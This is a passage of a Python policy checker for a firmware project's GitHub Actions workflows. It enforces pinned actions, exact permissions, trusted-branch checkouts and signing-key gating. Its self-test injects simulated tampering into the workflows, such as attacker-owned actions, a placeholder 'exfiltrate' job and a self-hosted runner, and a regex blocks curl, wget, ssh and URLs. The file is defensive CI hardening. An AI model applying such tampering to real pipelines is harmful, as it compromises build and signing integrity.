    require("ref: ${{ needs.validate.outputs.head-sha }}" in leg
            and "path: _ci-rebuild-source" not in leg
            and '--target "${{ matrix.target }}"' in leg
            and '"${{ needs.preview-version.outputs.version }}"' in leg
            and '"${{ needs.validate.outputs.head-sha }}"' in leg
            and "actions/download-artifact@" not in leg
            and "name: trusted-preview-target-${{ matrix.target }}-${{ needs.validate.outputs.head-sha }}" in leg,
            "signed-pr-preview.yml target legs must be default-owned, exact-head, producer-path-compatible and without producer access")
    trusted_rebuild = signed["trusted-rebuild"]
    require("ref: ${{ needs.validate.outputs.head-sha }}" in trusted_rebuild
            and "pattern: trusted-preview-target-*-${{ needs.validate.outputs.head-sha }}" in trusted_rebuild
            and "check-build-artifact-inventory.py" in trusted_rebuild
            and '--expected-source-sha "$SOURCE_SHA" --version "$DISPLAY_VERSION"' in trusted_rebuild
            and "name: trusted-preview-rebuild-${{ needs.validate.outputs.head-sha }}" in trusted_rebuild,
            "signed-pr-preview.yml join must require every independent target and bind the complete inventory")
    require("environment: firmware-signing" in signed["sign-preview"],
            "signed-pr-preview.yml signing job lost its protected environment")
    require(
        job_permissions(signed["sign-preview"], "signed-pr-preview.yml:sign-preview")
        == {
            "actions": "read",
            "contents": "write",
            "pages": "write",
            "pull-requests": "read",
        },
        "signed-pr-preview.yml protected permissions must be exact for artifact, PR and branch-backed Pages access",
    )
    preview_checkout_refs = re.findall(
        r"^\s+ref:\s*([^\n#]+?)\s*$", signed["sign-preview"], re.MULTILINE
    )
    require(
        preview_checkout_refs
        == ["${{ github.sha }}"]
        and signed["sign-preview"].count("persist-credentials: false") == 1
        and "ref: ${{ needs.validate.outputs.head-sha }}" not in signed["sign-preview"]
        and "_ci-source" not in signed["sign-preview"],
        "signed-pr-preview.yml protected signer must never check out PR code",
    )
    require(
        "check-build-artifact-inventory.py" in signed["sign-preview"]
        and "--compare-to _ci-independent" in signed["sign-preview"]
        and "--accept-workflow-attested-source" in signed["sign-preview"]
        and "--workflow-attested _ci-independent" in signed["sign-preview"]
        and "name: trusted-preview-rebuild-${{ needs.validate.outputs.head-sha }}"
        in signed["sign-preview"]
        and "name: firmware-independent-rebuild" not in signed["sign-preview"]
        and "Revalidate PR immediately before key provisioning" in signed["sign-preview"]
        and signed["sign-preview"].index("check-build-artifact-inventory.py")
        < signed["sign-preview"].index("Revalidate PR immediately before key provisioning")
        < signed["sign-preview"].index("Provision OTA signing key"),
        "signed-pr-preview.yml must compare exact-head workflow-attested bytes without a PR checkout",
    )
    require(
        signed["sign-preview"].count(TRUSTED_DEFAULT_ENV) == 3
        and signed["sign-preview"].count(TRUSTED_DEFAULT_FETCH) == 3
        and signed["sign-preview"].count(TRUSTED_DEFAULT_COMPARE) == 3,
        "signed-pr-preview.yml protected signer must bind key use and both publications "
        "to the current trusted default SHA",
    )
    for begin, end in (
        ("Revalidate PR immediately before key provisioning", "Provision OTA signing key"),
        ("Revalidate PR immediately before signed artifact upload",
         "Upload current-head signed hardware-test artifact"),
        ("Revalidate PR immediately before publication", "Publish signed PR preview to gh-pages"),
    ):
        start = signed["sign-preview"].find(begin)
        finish = signed["sign-preview"].find(end, start + 1)
        segment = signed["sign-preview"][start:finish]
        require(
            start >= 0 and finish > start
            and TRUSTED_DEFAULT_ENV in segment
            and TRUSTED_DEFAULT_FETCH in segment
            and TRUSTED_DEFAULT_COMPARE in segment,
            f"signed-pr-preview.yml {begin}: current trusted default SHA check is missing",
        )
    require(
        not re.search(
            r"(?:^|\s)(?:bash|sh|python3|node)\s+_ci-(?:input|independent)/|"
            r"(?:^|\s)\./_ci-(?:input|independent)/|"
            r"working-directory:\s*_ci-(?:input|independent)",
            signed["sign-preview"],
            re.MULTILINE,
        ),
        "signed-pr-preview.yml protected job must never execute a downloaded artifact",
    )
    require(
        signed["sign-preview"].count(
            "./scripts/select-release-version.sh --latest-published-stable"
        ) == 1
        and 'version="${base}-PR-${PR_NUMBER}"' in signed["sign-preview"]
        and 'EXPECTED_VERSION: ${{ steps.trusted-version.outputs.version }}'
        in signed["sign-preview"]
        and 'if [ "$version" != "$EXPECTED_VERSION" ]; then' in signed["sign-preview"]
        and signed["sign-preview"].index(
            "./scripts/select-release-version.sh --latest-published-stable"
        ) < signed["sign-preview"].index("Provision OTA signing key"),
        "signed-pr-preview.yml protected signer must derive and require the exact stable-base version",
    )
    preview_pages_check = "python3 scripts/check-release-pages-bytes.py"
    preview_upload_revalidation = "Revalidate PR immediately before signed artifact upload"
    preview_upload = "actions/upload-artifact@"
    require(preview_pages_check in signed["sign-preview"] and
            signed["sign-preview"].index(preview_pages_check) <
            signed["sign-preview"].index("./scripts/publish-pages-branch.sh"),
            "signed-pr-preview.yml must bind all local 16/16 Pages parts before publication")
    preview_upload_revalidation = "Revalidate PR immediately before signed artifact upload"
    require(
        preview_upload_revalidation in signed["sign-preview"]
        and "actions/upload-artifact@" in signed["sign-preview"]
        and signed["sign-preview"].index(preview_pages_check)
        < signed["sign-preview"].index(preview_upload_revalidation)
        < signed["sign-preview"].index("actions/upload-artifact@"),
        "signed-pr-preview.yml must locally bind and revalidate immediately before each upload",
    )
    require(
        "name: tesla-key-esp32-pr${{ needs.validate.outputs.pr }}-${{ needs.validate.outputs.head-sha }}"
        in signed["sign-preview"],
        "signed-pr-preview.yml artifact name must bind the exact PR head SHA",
    )
    preview_root_paths = Counter(
        {
            template.format(version="${{ steps.metadata.outputs.version }}"): 1
            for template in SIGNED_ROOT_TEMPLATES
        }
    )
    require(
        signed_root_upload_paths(signed["sign-preview"]) == preview_root_paths
        and signed["sign-preview"].count(
            "python3 scripts/check-signed-root-inventory.py ."
        ) == 1
        and "tesla-key-esp32*.bin" not in signed["sign-preview"],
        "signed-pr-preview.yml must gate and explicitly list the exact 12 root BINs before upload",
    )
    require(
        preview_upload_revalidation in signed["sign-preview"] and
        signed["sign-preview"].index(preview_pages_check) <
        signed["sign-preview"].index(preview_upload_revalidation) <
        signed["sign-preview"].index(preview_upload) <
        signed["sign-preview"].index("Revalidate PR immediately before publication") <
        signed["sign-preview"].index("./scripts/publish-pages-branch.sh"),
        "signed-pr-preview.yml must revalidate the current PR head immediately before each upload",
    )
    require(
        "name: tesla-key-esp32-pr${{ needs.validate.outputs.pr }}-${{ needs.validate.outputs.head-sha }}"
        in signed["sign-preview"],
        "signed-pr-preview.yml signed artifact identity must include the exact PR head SHA",
    )
    preview_pages_source = "python3 scripts/check-pages-source.py"
    preview_publication_revalidation = "Revalidate PR immediately before publication"
    preview_publication = "- name: Publish signed PR preview to gh-pages"
    require(
        signed["sign-preview"].count(preview_pages_source) == 2
        and signed["sign-preview"].index("Revalidate PR immediately before key provisioning")
        < signed["sign-preview"].index("Provision OTA signing key")
        and signed["sign-preview"].index(preview_pages_check)
        < signed["sign-preview"].index(preview_publication_revalidation)
        < signed["sign-preview"].index(preview_publication),
        "signed-pr-preview.yml must validate branch-backed Pages before signing and publication",
    )
    require(
        'echo "trusted default branch advanced; refusing stale Pages publication" >&2\n'
        "            exit 1\n"
        "          fi\n\n"
        "      - name: Publish signed PR preview to gh-pages"
        in signed["sign-preview"],
        "signed-pr-preview.yml branch mutation must be adjacent to current-default validation",
    )

    cleanup = jobs_by_file.get("pr-preview-cleanup.yml")
    require(cleanup is not None and job_has_need(cleanup.get("reconcile-stale", ""), "discover-stale"),
            "pr-preview-cleanup.yml reconciliation DAG drifted")
    require(
        job_permissions(cleanup["cleanup-event"], "pr-preview-cleanup.yml:cleanup-event")
        == {"contents": "write", "pages": "write", "pull-requests": "read"}
        and job_permissions(cleanup["reconcile-stale"], "pr-preview-cleanup.yml:reconcile-stale")
        == {"contents": "write", "pages": "write", "pull-requests": "read"},
        "pr-preview-cleanup.yml mutator permissions must retain exact branch and Pages-read scope",
    )
    cleanup_text = contents["pr-preview-cleanup.yml"]
    require(
        re.search(r"^  pull_request_target:\s*$", cleanup_text, re.MULTILINE) is not None
        and re.search(r"^  pull_request:\s*$", cleanup_text, re.MULTILINE) is None
        and "github.event_name == 'pull_request_target'" in cleanup["cleanup-event"]
        and "github.event_name == 'pull_request'" not in cleanup["cleanup-event"]
        and "ref: ${{ github.event.repository.default_branch }}" in cleanup["cleanup-event"]
        and "github.event.pull_request.base.sha" not in cleanup["cleanup-event"]
        and "github.event.pull_request.base.ref" not in cleanup["cleanup-event"]
        and "ref: ${{ github.event.pull_request.head" not in cleanup["cleanup-event"]
        and "github.head_ref" not in cleanup["cleanup-event"],
        "pr-preview-cleanup.yml must execute current trusted default-branch workflow/code for PR mutations",
    )
    cleanup_source = "python3 scripts/check-pages-source.py"
    require(
        cleanup["cleanup-event"].count(cleanup_source) == 1
        and cleanup["reconcile-stale"].count(cleanup_source) == 1
        and cleanup["cleanup-event"].index(cleanup_source)
        < cleanup["cleanup-event"].index("./scripts/reconcile-pr-previews.sh remove-if-stale")
        and cleanup["reconcile-stale"].index(cleanup_source)
        < cleanup["reconcile-stale"].index("./scripts/reconcile-pr-previews.sh remove-if-stale"),
        "pr-preview-cleanup.yml must validate branch-backed Pages before every branch mutation",
    )

    policy_text = contents.get("pr-policy.yml")
    policy = jobs_by_file.get("pr-policy.yml")
    require(policy_text is not None and policy is not None and "current-head-records" in policy,
            "pr-policy.yml current-head-records job is missing")
    require(re.search(r"^  pull_request_target:\s*$", policy_text, re.MULTILINE) is not None,
            "pr-policy.yml must use pull_request_target trusted default-branch execution")
    policy_steps = workflow_model(root / ".github/workflows/pr-policy.yml", policy_text)["jobs"]["current-head-records"]["steps"]
    require(len(policy_steps) == 2, "pr-policy.yml must have checkout and metadata validation steps")
    policy_checkout_with = policy_steps[0].get("with", {})
    require(isinstance(policy_checkout_with, dict)
            and "github.event.pull_request.base.sha" not in str(policy_checkout_with.get("ref") or "")
            and "ref: ${{ github.event.pull_request.base.sha }}" not in policy["current-head-records"]
            and "ref: ${{ github.event.pull_request.head" not in policy["current-head-records"]
            and policy_checkout_with.get("ref") == "${{ github.event.repository.default_branch }}",
            "pr-policy.yml must check out only the trusted default branch")
    require(str(policy_checkout_with.get("fetch-depth")) == "0",
            "pr-policy.yml checkout must retain full history (fetch-depth: 0)")
    policy_env = policy_steps[1].get("env", {})
    policy_run = policy_steps[1].get("run", "")
    require(policy_env.get("PR_EVENT_HEAD") == "${{ github.event.pull_request.head.sha }}" and
            policy_env.get("PR_EVENT_BASE") == "${{ github.event.pull_request.base.sha }}" and
            '--expected-head "$PR_EVENT_HEAD"' in policy_run and '--expected-base "$PR_EVENT_BASE"' in policy_run,
            "pr-policy.yml must bind metadata to the event head and trusted base")
    require("persist-credentials: false" in policy_text,
            "pr-policy.yml checkout credentials must not persist")
    require("require-pr-gates.sh" in policy["current-head-records"] and "--check --pr" in policy["current-head-records"],
            "pr-policy.yml must evaluate current server-side PR metadata")
    require("contents: write" not in policy_text and "pull-requests: write" not in policy_text,
            "pr-policy.yml must remain read-only")
    for name, text in contents.items():
        if name not in {"pr-policy.yml", "pr-preview-cleanup.yml"}:
            require("pull_request_target:" not in text,
                    f"{name}: pull_request_target is reserved for trusted PR metadata/mutation policy")

    bench_text = contents.get("bench-acceptance.yml")
    bench = jobs_by_file.get("bench-acceptance.yml")
    require(bench_text is not None and bench is not None and set(bench) == {"ingest-report"},
            "bench-acceptance.yml must contain only the inert ingest-report job")
    bench_job = bench["ingest-report"]
    require("workflow_dispatch:" in bench_text and "pull_request" not in bench_text,
            "bench-acceptance.yml must be an explicit manual report ingest")
    require("report-json:" in bench_text and "artifact-run-id:" not in bench_text and
            "REPORT_JSON: ${{ inputs.report-json }}" in bench_job,
            "bench-acceptance.yml must ingest its own privacy-safe report-json dispatch input")
    expected_bench_actions = [
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
    ]
    bench_actions = re.findall(r"^\s+uses:\s*([^\s#]+)", bench_job, re.MULTILINE)
    require(bench_actions == expected_bench_actions,
            "bench-acceptance.yml actions must be exactly trusted checkout plus artifact upload")
    expected_step_names = [
        "Check out trusted default-branch validator",
        "Materialize inert report input",
        "Validate schema, plausibility and requested identity",
        "Publish the validated inert report",
        "Record validated artifact identity",
    ]
    step_names = re.findall(r"^      - name:\s*([^\n]+?)\s*$", bench_job, re.MULTILINE)
    require(step_names == expected_step_names and len(re.findall(r"^      - ", bench_job, re.MULTILINE)) == 5,
            "bench-acceptance.yml step inventory must be exact")
    expected_run_blocks = (
        "set -euo pipefail\n"
        "umask 077\n"
        'mkdir -p "$(dirname "$REPORT_PATH")"\n'
        'printf \'%s\' "$REPORT_JSON" > "$REPORT_PATH"',
        "set -euo pipefail\n"
        "printf '%s' \"$EXPECTED_SHA\" | grep -Eq '^[0-9a-f]{40}$'\n"
        "printf '%s' \"$EXPECTED_ARTIFACT_SHA256\" | grep -Eq '^[0-9a-f]{64}$'\n"
        'python3 scripts/check-bench-acceptance.py "$REPORT_PATH" \\\n'
        '  --expect-source-sha "$EXPECTED_SHA" \\\n'
        '  --expect-artifact-sha256 "$EXPECTED_ARTIFACT_SHA256" \\\n'
        '  --expect-profile "$EXPECTED_PROFILE" \\\n'
        '  --expect-target "$EXPECTED_TARGET"\n'
        'report_sha256="$(sha256sum "$REPORT_PATH" | cut -d \' \' -f 1)"\n'
        "printf 'report-sha256=%s\\n' \"$report_sha256\" >> \"$GITHUB_OUTPUT\"",
        "set -euo pipefail\n"
        "{\n"
        "  printf '### Bench report ingest\\n\\n'\n"
        "  printf -- '- Report artifact: `%s`\\n' \"$ARTIFACT_NAME\"\n"
        "  printf -- '- Validated report.json SHA-256: `%s`\\n' \"$REPORT_SHA256\"\n"
        "  printf -- '- Actions artifact ID: `%s`\\n' \"$ARTIFACT_ID\"\n"
        "  printf -- '- Actions artifact digest: `%s`\\n' \"$ARTIFACT_DIGEST\"\n"
        "  printf -- '- Evidence boundary: schema/plausibility checked; bench observations, "
        "source, firmware hash, NVS preservation and signature verification are operator-declared.\\n'\n"
        '} >> "$GITHUB_STEP_SUMMARY"',
    )
    require(literal_run_blocks(bench_job) == expected_run_blocks,
            "bench-acceptance.yml run blocks must match the inert command allowlist exactly")
    require("github.ref == format('refs/heads/{0}', github.event.repository.default_branch)" in bench_job,
            "bench-acceptance.yml must refuse non-default-branch workflow code")
    require("ref: ${{ github.sha }}" in bench_job and "persist-credentials: false" in bench_job,
            "bench-acceptance.yml must check out the exact trusted dispatch commit")
    require("actions/download-artifact@" not in bench_job,
            "bench-acceptance.yml must produce its validated report, not download an absent producer")
    materialize = 'printf \'%s\' "$REPORT_JSON" > "$REPORT_PATH"'
    validator = 'python3 scripts/check-bench-acceptance.py "$REPORT_PATH"'
    report_digest = 'printf \'report-sha256=%s\\n\' "$report_sha256" >> "$GITHUB_OUTPUT"'
    uploader = "uses: actions/upload-artifact@"
    summary = "- name: Record validated artifact identity"
    require(materialize in bench_job and validator in bench_job and report_digest in bench_job and
            bench_job.count(uploader) == 1 and
            summary in bench_job and
            bench_job.index(materialize) < bench_job.index(validator) < bench_job.index(report_digest)
            < bench_job.index(uploader) < bench_job.index(summary),
            "bench-acceptance.yml must materialize, validate, fingerprint, upload and summarize in that order")
    require(
        report_digest + "\n      - name: Publish the validated inert report" in bench_job,
        "bench-acceptance.yml must upload immediately after fingerprinting the validated JSON",
    )
    require("expected-artifact-sha256:" in bench_text and
            "expected-source-sha:" in bench_text and "expected-profile:" in bench_text and
            "expected-target:" in bench_text and
            "EXPECTED_SHA: ${{ inputs.expected-source-sha }}" in bench_job and
            "EXPECTED_ARTIFACT_SHA256: ${{ inputs.expected-artifact-sha256 }}" in bench_job and
            "EXPECTED_PROFILE: ${{ inputs.expected-profile }}" in bench_job and
            "EXPECTED_TARGET: ${{ inputs.expected-target }}" in bench_job and
            "printf '%s' \"$EXPECTED_SHA\" | grep -Eq '^[0-9a-f]{40}$'" in bench_job and
            "printf '%s' \"$EXPECTED_ARTIFACT_SHA256\" | grep -Eq '^[0-9a-f]{64}$'" in bench_job and
            '--expect-source-sha "$EXPECTED_SHA"' in bench_job and
            '--expect-artifact-sha256 "$EXPECTED_ARTIFACT_SHA256"' in bench_job and
            '--expect-profile "$EXPECTED_PROFILE"' in bench_job and
            '--expect-target "$EXPECTED_TARGET"' in bench_job,
            "bench-acceptance.yml must compare all four explicit operator identity inputs")
    require("id: upload-report" in bench_job and
            "name: bench-acceptance-report-${{ github.run_id }}-${{ inputs.expected-source-sha }}" in bench_job and
            "path: ${{ runner.temp }}/bench-acceptance/report.json" in bench_job and
            "if-no-files-found: error" in bench_job,
            "bench-acceptance.yml upload must bind the run ID, source SHA and exact validated path")
    require(
        bench_text.count("${{ runner.temp }}") == 3
        and bench_job.count("${{ runner.temp }}") == 3
        and "    env:\n      REPORT_PATH: ${{ runner.temp }}" not in bench_job
        and bench_job.count(
            "REPORT_PATH: ${{ runner.temp }}/bench-acceptance/report.json"
        ) == 2,
        "bench-acceptance.yml may resolve runner.temp only inside runner-backed steps",
    )
    require("ARTIFACT_ID: ${{ steps.upload-report.outputs.artifact-id }}" in bench_job and
            "ARTIFACT_DIGEST: ${{ steps.upload-report.outputs.artifact-digest }}" in bench_job and
            "REPORT_SHA256: ${{ steps.validate-report.outputs.report-sha256 }}" in bench_job and
            '>> "$GITHUB_STEP_SUMMARY"' in bench_job and
            "operator-declared" in bench_job,
            "bench-acceptance.yml summary must record artifact ID/digest and the evidence boundary")
    require("secrets." not in bench_text and "actions: write" not in bench_text and
            "contents: write" not in bench_text,
            "bench-acceptance.yml must remain secret-free and read-only")
    require(not re.search(
        r"\b(?:curl|wget|ssh|scp|socat|telnet|esptool(?:\.py)?|idf\.py)\b|"
        r"/dev/(?:tty|cu\.)|https?://",
        bench_job,
    ), "bench-acceptance.yml must not contact or control hardware/vehicle/network endpoints")

    for key, expected_digest in EXPECTED_PRIVILEGED_JOB_SHA256.items():
        filename, job_name = key
        actual_digest = hashlib.sha256(
            jobs_by_file[filename][job_name].encode("utf-8")
        ).hexdigest()
        require(
            actual_digest == expected_digest,
            f"{filename}:{job_name}: exact privileged job schema drift "
            "(step order/name/uses/with/env/if/run must be reviewed as one unit)",
        )


def replace_once(path: Path, old: str, new: str) -> None:
    text = path.read_text(encoding="utf-8")
    if text.count(old) < 1:
        raise PolicyError(f"self-test fixture text is absent from {path.name}: {old}")
    path.write_text(text.replace(old, new, 1), encoding="utf-8")


def self_test(root: Path) -> None:
    validate(root)
    # Replay checkout selection for an old PR whose historical base lacks the current
    # producer/checker pair. This is an offline source-selection fixture, not an Actions run.
    cleanup_path = root / ".github/workflows/pr-preview-cleanup.yml"
    cleanup_model = workflow_model(cleanup_path, cleanup_path.read_text(encoding="utf-8"))
    checkout_ref = cleanup_model["jobs"]["cleanup-event"]["steps"][0]["with"]["ref"]
    context_refs = {
        "${{ github.event.repository.default_branch }}": "maintained-default",
        "${{ github.event.pull_request.base.sha }}": "historical-base",
    }
    with tempfile.TemporaryDirectory(prefix="workflow-policy-old-pr-cleanup-") as directory:
        fixture = Path(directory)
        current = fixture / "maintained-default/scripts"
        old = fixture / "historical-base/scripts"
        current.mkdir(parents=True)
        old.mkdir(parents=True)
        helpers = ("reconcile-pr-previews.sh", "check-pages-source.py", "check-pr-preview-served.py")
        for helper in helpers:
            shutil.copyfile(root / "scripts" / helper, current / helper)
        (old / "reconcile-pr-previews.sh").write_text("printf 'preview absent\\n'\n", encoding="utf-8")
        require(not (old / "check-pr-preview-served.py").exists(), "old-base fixture unexpectedly has the checker")
        selected_ref = context_refs.get(checkout_ref)
        require(selected_ref is not None, "cleanup checkout has no supported trusted source selection")
        selected = fixture / selected_ref / "scripts"
        require(all((selected / helper).is_file() for helper in helpers),
                "old PR cleanup selected a historical base without the current helpers")
        require((selected / "reconcile-pr-previews.sh").read_bytes()
                == (current / "reconcile-pr-previews.sh").read_bytes(),
                "old PR cleanup selected an incompatible decision producer")
    renovate_workflow = (root / ".github/workflows/renovate.yaml").read_text(encoding="utf-8")
    renovate_actions = ACTION.findall(renovate_workflow)
    require(
        len(renovate_actions) == 1 and renovate_actions[0].startswith("renovatebot/github-action@"),
        "renovate.yaml: expected single renovatebot/github-action action",
    )
    current_renovate_action = renovate_actions[0]
    mutations = [
        ("cancel-protected-main", "build.yml", "  cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}",
         "  cancel-in-progress: true", "main publication must remain serialized"),
        ("disabled-dev-host-watch", "build.yml", "shell: python3 scripts/run-current-dev.py bash -e {0}",
         "shell: bash", "must watch every Dev host command"),
        ("dev-watch-extra-container-env", "build.yml", "'-e GITHUB_EVENT_NAME",
         "'-e OTHER_VALUE -e GITHUB_EVENT_NAME", "must watch Dev builds using only GitHub"),
        ("watcher-required-on-old-pr", "build.yml",
         "${{ github.event_name == 'push' && github.ref == 'refs/heads/main' && 'python3 ./scripts/run-current-dev.py' || '' }}",
         "python3 ./scripts/run-current-dev.py", "must watch Dev builds using only GitHub"),
        ("publication-filter-missing", "build.yml", "          filter: blob:none\n", "", "publication checkout must retain exact source/full history"),
        ("publication-filter-changed", "build.yml", "          filter: blob:none\n", "          filter: tree:0\n", "publication checkout must retain exact source/full history"),
        ("publication-history-shallow", "build.yml", "          fetch-depth: 0\n          filter: blob:none", "          fetch-depth: 1\n          filter: blob:none", "publication checkout must retain exact source/full history"),
        ("publication-sparse-tree", "build.yml", "          filter: blob:none\n", "          filter: blob:none\n          sparse-checkout: scripts\n", "publication checkout must retain exact source/full history"),
        ("compiler-history-filtered", "build.yml", "          ref: ${{ github.event.pull_request.head.sha || github.sha }}\n          fetch-depth: 0", "          ref: ${{ github.event.pull_request.head.sha || github.sha }}\n          fetch-depth: 0\n          filter: blob:none", "compiler and host checkouts must retain self-contained historical blobs"),
        ("gh-slurp-jq", "signed-pr-preview.yml", "gh api --paginate --slurp", "gh api --jq . --paginate --slurp", "--slurp cannot use --jq"),
        ("gh-slurp-template", "signed-pr-preview.yml", "gh api --paginate --slurp", "gh api --template '{{.}}' --paginate --slurp", "--slurp cannot use --jq"),
        ("gh-slurp-short-jq", "signed-pr-preview.yml", "gh api --paginate --slurp", "gh api -q . --paginate --slurp", "--slurp cannot use --jq"),
        ("gh-slurp-short-template", "signed-pr-preview.yml", "gh api --paginate --slurp", "gh api -t '{{.}}' --paginate --slurp", "--slurp cannot use --jq"),
        ("preview-full-host-need", "signed-pr-preview.yml", "needs: [validate, trusted-rebuild, trusted-host]", "needs: [validate, trusted-rebuild]", "validation and trusted rebuild"),
        ("preview-full-host-profile", "signed-pr-preview.yml", "./scripts/run-mock-tests.sh --require-all", "./scripts/run-mock-tests.sh --require-all --profile browser", "host acceptance commands must not be reduced"),
        ("preview-full-host-suite", "signed-pr-preview.yml", "suite: [logic, protocol]", "suite: [logic]", "both suites before signing"),
        ("main-host-coverage", "build.yml", "        run: ./scripts/run-mock-tests.sh --require-all",
         "        if: false\n        run: ./scripts/run-mock-tests.sh --require-all",
         "all publication host steps must run"),
        ("missing-dev-host-shard", "build.yml", '["runtime-browser","policy"]', '["runtime-browser"]',
         "must require both Dev host shards and the full manual suite"),
        ("manual-host-evidence-name", "build.yml",
         "name: ${{ matrix.shard == 'full' && 'logic-test' || format('logic-test ({0})', matrix.shard) }}",
         "name: logic-test (full)", "must preserve the manual host evidence name"),
        ("prepared-relevance-missing", "build.yml", "firmware: ${{ steps.changes.outputs.firmware }}", "firmware: no", "cumulative fail-closed firmware decision"),
        ("prepared-relevance-stale", "build.yml", "FIRMWARE_RELEVANT: ${{ needs.prepare.outputs.firmware }}", "FIRMWARE_RELEVANT: no", "consume the prepared firmware decision"),
        ("preview-target-omission", "signed-pr-preview.yml", "target: [esp32, esp32s3, esp32c3, esp32c6]", "target: [esp32, esp32s3, esp32c3]", "exact four-target matrix"),
        ("preview-target-include", "signed-pr-preview.yml", "        target: [esp32, esp32s3, esp32c3, esp32c6]", "        target: [esp32, esp32s3, esp32c3, esp32c6]\n        include: [{target: esp32c5}]", "exact four-target matrix"),
        ("preview-join-missing-need", "signed-pr-preview.yml", "needs: [validate, preview-version, trusted-rebuild-target]", "needs: [validate, preview-version]", "primary-isolated"),
        ("preview-wrong-target-artifact", "signed-pr-preview.yml", "pattern: trusted-preview-target-*-${{ needs.validate.outputs.head-sha }}", "pattern: firmware-target-*", "complete inventory"),
        ("quoted-job-permission", "build.yml", "      pages: read\n", '      issues: "write"\n      pages: read\n', "permissions must match the exact reviewed inventory"),
        ("single-quoted-job-permission", "build.yml", "      pages: read\n", "      issues: 'write'\n      pages: read\n", "permissions must match the exact reviewed inventory"),
        ("quoted-permission-key", "build.yml", "      pages: read\n", '      "issues": write\n      pages: read\n', "permissions must match the exact reviewed inventory"),
        ("quoted-top-permission", "build.yml", "permissions:\n  contents: read\n", 'permissions:\n  contents: read\n  issues: "write"\n', "top-level permissions must be exact"),
        ("flow-permission", "build.yml", "    permissions:\n      contents: read\n    strategy:", '    permissions: {contents: read, issues: "write"}\n    strategy:', "job-level permissions are missing"),
        ("matrix-exclude-target", "build.yml", "        target: [esp32, esp32s3, esp32c3, esp32c6]\n", "        target: [esp32, esp32s3, esp32c3, esp32c6]\n        exclude: [{target: esp32c6}]\n", "exact four-target matrix"),
        ("matrix-include-target", "build.yml", "        target: [esp32, esp32s3, esp32c3, esp32c6]\n", "        target: [esp32, esp32s3, esp32c3, esp32c6]\n        include: [{target: esp32c5}]\n", "exact four-target matrix"),
        ("matrix-extra-dimension", "build.yml", "        target: [esp32, esp32s3, esp32c3, esp32c6]\n", "        target: [esp32, esp32s3, esp32c3, esp32c6]\n        other: [unexpected]\n", "exact four-target matrix"),
        ("independent-matrix-exclude", "build.yml", "        target: [esp32, esp32s3, esp32c3, esp32c6]\n    steps:", "        target: [esp32, esp32s3, esp32c3, esp32c6]\n        exclude: [{target: esp32c6}]\n    steps:", "exact four-target matrix"),
        ("flow-style-action-pin", "build.yml", "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1",
         "      - { uses: attacker/action@main }\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1", "40-hex"),
        ("unprivileged-runner", "build.yml", "runs-on: ubuntu-26.04", "runs-on: self-hosted", "reviewed runner"),
        ("extra-trigger", "build.yml", "on:\n", "on:\n  issue_comment:\n", "trigger schema drift"),
        ("preview-extra-dispatch", "signed-pr-preview.yml", "on:\n", "on:\n  workflow_dispatch:\n", "trigger schema drift"),
        ("cleanup-widen-events", "pr-preview-cleanup.yml", "types: [closed, synchronize, unlabeled]", "types: [closed, synchronize, unlabeled, opened]", "trigger schema drift"),
        ("preview-eligibility", "signed-pr-preview.yml", 'if [ "$state" = open ]', 'if [ true ]', "exact privileged job schema drift"),
        ("cleanup-fork-guard", "pr-preview-cleanup.yml", "      && github.event.pull_request.head.repo.full_name == github.repository\n", "", "exact privileged job schema drift"),
        ("cleanup-concurrency", "pr-preview-cleanup.yml", "      group: signed-preview-${{ github.event.pull_request.number }}", "      group: uncoordinated", "exact privileged job schema drift"),
        ("idf-image-input", "build.yml", "IDF_IMAGE: ${{ steps.toolchain.outputs.image }}", "IDF_IMAGE: espressif/idf:v6.1", "ESP-IDF image must bind"),
        ("idf-image-output-missing", "build.yml", '          echo "image=$(./scripts/idf-version.sh --image)" >> "$GITHUB_OUTPUT"\n', "", "toolchain step must emit image output"),
        ("mirror-extra-trigger", "mirror-idf-image.yml", "on:\n", "on:\n  pull_request:\n", "trigger schema drift"),
        ("mirror-dispatch-guard", "mirror-idf-image.yml", "    if: github.event_name != 'workflow_dispatch' || github.ref == format('refs/heads/{0}', github.event.repository.default_branch)\n", "", "exact privileged job schema drift"),
        ("mirror-action-pin", "mirror-idf-image.yml", "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", "actions/checkout@main", "40-hex"),
        ("target-matrix", "build.yml", "target: [esp32, esp32s3, esp32c3, esp32c6]", "target: [esp32, esp32s3, esp32c3, esp32c5]", "exact four-target matrix"),
        ("action-pin", "build.yml", "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
         "actions/checkout@main", "40-hex"),
        ("action-owner", "build.yml",
         "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
         "attacker/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
         "action inventory drift"),
        ("action-valid-sha", "build.yml",
         "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
         "actions/upload-artifact@0123456789abcdef0123456789abcdef01234567",
         "action inventory drift"),
        ("renovate-action-pin", "renovate.yaml",
         current_renovate_action,
         "renovatebot/github-action@main", "40-hex"),
        ("renovate-action-owner", "renovate.yaml",
         current_renovate_action,
         current_renovate_action.replace("renovatebot/", "attacker/", 1),
         "action inventory drift"),
        ("renovate-extra-action", "renovate.yaml",
         "          token: ${{ secrets.RENOVATE_TOKEN }}\n",
         "          token: ${{ secrets.RENOVATE_TOKEN }}\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n",
         "action inventory drift"),
        ("extra-build-job", "build.yml", "jobs:\n",
         "jobs:\n  exfiltrate:\n    runs-on: ubuntu-26.04\n"
         "    timeout-minutes: 1\n    permissions:\n      contents: write\n"
         "    steps:\n      - run: true\n",
         "job inventory drift"),
        ("top-level-write", "build.yml", "permissions:\n  contents: read\n",
         "permissions:\n  contents: read\n  issues: write\n",
         "top-level permissions must be exact"),
        ("build-dag", "build.yml", "  build-target:\n    needs: prepare\n", "  build-target:\n", "must need prepare"),
        ("build-host-gate", "build.yml",
         "    needs: [logic-test, logic-harness, build, independent-rebuild]\n",
         "    needs: [logic-harness, build, independent-rebuild]\n", "both host gates and both build inventories"),
        ("build-run-mode", "build.yml",
